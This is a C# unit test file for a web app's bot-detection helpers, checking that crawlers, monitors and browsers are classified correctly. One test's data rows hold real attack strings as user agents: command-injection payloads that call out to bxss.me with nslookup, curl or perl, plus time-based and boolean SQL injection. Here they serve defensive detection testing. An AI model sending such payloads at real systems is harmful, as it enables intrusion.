using System.Web;
using Microsoft.AspNetCore.Http;
using Moq;
using Ph.BasePackage.Extensions;

namespace Ph.Tests.BasePackage.Helpers
{
    [TestClass()]
    public class BotRequestTests
    {
        private static Mock<HttpRequest> CreateMockRequest(string userAgent = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36", string path = "/somepath", string? query = null, bool sameSite = true, string? accept = null)
        {
            var request = new Mock<HttpRequest>();
            request.Setup(x => x.Scheme).Returns("https");
            request.Setup(x => x.Host).Returns(HostString.FromUriComponent("https://localhost:44377"));
            request.Setup(x => x.PathBase).Returns(PathString.FromUriComponent(path));
            request.Setup(x => x.Headers.UserAgent).Returns(userAgent);

            if (!string.IsNullOrEmpty(query))
            {
                request.Setup(x => x.QueryString).Returns(new QueryString(query));
            }

            if (sameSite)
            {
                request.Setup(x => x.Headers["Sec-Fetch-Site"]).Returns("same-site");
            }

            if (!string.IsNullOrEmpty(accept))
            {
                request.Setup(x => x.Headers.Accept).Returns(accept);
            }

            return request;
        }

        [TestMethod]
        [DataRow("Fuzz Faster U Fool v2.1.0-dev")]
        [DataRow("Fuzz Faster U Fool v2.0.0")]
        [DataRow("HttP://bxss.me/t/xss.html?%00")]
        [DataRow("$(nslookup -q=cname hitmnkphacdcb956b9.bxss.me||curl hitmnkphacdcb956b9.bxss.me)")]
        [DataRow("(nslookup hitetbzqievobe001a.bxss.me||perl -e \"gethostbyname('hitetbzqievobe001a.bxss.me')\")")]
        [DataRow("0'XOR(if(now()=sysdate(),sleep(9*1),0))XOR'Z")]
        [DataRow("glAtiDW6')) OR 720=(SELECT 720 FROM PG_SLEEP(15))--")]
        [DataRow("-1 OR 2+87-87-1=0+0+0+1")]
        [DataRow(")))))))))))))))))))))))))))))))))))))))))))))))))))))))))))))))))))))")]
        public void Request_ContainsMaliciousUserAgent(string userAgent)
        {
            var request = CreateMockRequest(userAgent);

            Assert.IsTrue(request.Object.IsAMaliciousBot());
        }

        [TestMethod]
        [DataRow("Mozilla/5.0 (X11; Linux x86_64; rv:68.0) Gecko/20100101 Firefox/68.0")]
        [DataRow("Fuzz Faster U Fool v2.0.0")]
        public void Request_GetUserAgent(string userAgent)
        {
            var request = CreateMockRequest(userAgent);

            var requestUserAgent = request.Object.GetUserAgent();

            Assert.IsTrue(requestUserAgent.InvariantEquals(userAgent));
        }

        [TestMethod]
        [DataRow("Mozilla/5.0 (Linux; Android 6.0.1; Nexus 5X Build/MMB29P) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.6045.123 Mobile Safari/537.36 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")]
        [DataRow("Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)")]
        [DataRow("Mozilla/5.0 (compatible; BLEXBot/1.0; +http://webmeup-crawler.com/)")]
        [DataRow("IndeedBot 1.1")]
        [DataRow("Mozilla/5.0 (compatible; DotBot/1.2; +https://opensiteexplorer.org/dotbot; help@moz.com)")]
        [DataRow("AdsBot-Google (+http://www.google.com/adsbot.html)")]
        [DataRow("Mozilla/5.0 (compatible; botify; http://botify.com)")]
        [DataRow("ZoominfoBot (zoominfobot at zoominfo dot com)")]
        [DataRow("BarklisBot/1.0 (Site: https://barklis.com)")]
        public void Request_IsProbablyABot(string userAgent)
        {
            var request = CreateMockRequest(userAgent);

            Assert.IsTrue(request.Object.IsProbablyABot(checkCookies: false));
        }

        [TestMethod]
        [DataRow("Mozilla/5.0+(compatible; UptimeRobot/2.0; http://www.uptimerobot.com/)")]
        [DataRow("LogicMonitor SiteMonitor/1.0")]
        public void Request_IsAllowedBot(string userAgent)
        {
            var request = CreateMockRequest(userAgent);

            Assert.IsFalse(request.Object.IsProbablyABot(checkCookies: false));
        }

        [TestMethod]
        [DataRow("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36")]
        [DataRow("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36")]
        [DataRow("Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/125.0.6422.51 Mobile/15E148 Safari/604.1")]
        [DataRow("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.53 Mobile Safari/537.36")]
        [DataRow("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/124.0.2478.109")]
        [DataRow("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/124.0.2478.109")]
        [DataRow("Mozilla/5.0 (Linux; Android 10; HD1913) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.53 Mobile Safari/537.36 EdgA/124.0.2478.104")]
        [DataRow("Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 EdgiOS/124.2478.105 Mobile/15E148 Safari/605.1.15")]
        [DataRow("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0")]
        [DataRow("Mozilla/5.0 (Macintosh; Intel Mac OS X 14.5; rv:126.0) Gecko/20100101 Firefox/126.0")]
        [DataRow("Mozilla/5.0 (X11; Linux i686; rv:126.0) Gecko/20100101 Firefox/126.0")]
        [DataRow("Mozilla/5.0 (iPhone; CPU iPhone OS 14_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/126.0 Mobile/15E148 Safari/605.1.15")]
        [DataRow("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0")]
        public void Request_IsProbablyAHuman(string userAgent)
        {
            var request = CreateMockRequest(userAgent, accept: "*/*");

            Assert.IsFalse(request.Object.IsProbablyABot(checkCookies: false));
        }

        [TestMethod]
        [DataRow("Mozilla/5.0(compatible;PetalBot;+https://webmaster.petalsearch.com/site/petalbot)")]
        [DataRow("Mozilla/5.0 (Linux; Android 7.0;)AppleWebKit/537.36 (KHTML, like Gecko)Mobile Safari/537.36 (compatible;PetalBot;+https://webmaster.petalsearch.com/site/petalbot)")]
        [DataRow("Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)")]
        [DataRow("Mozilla/5.0 (compatible; BLEXBot/1.0; +http://webmeup-crawler.com/)")]
        public void Request_IsBadBot(string userAgent)
        {
            var request = CreateMockRequest(userAgent);

            Assert.IsTrue(request.Object.IsABadBot());
        }
    }
}
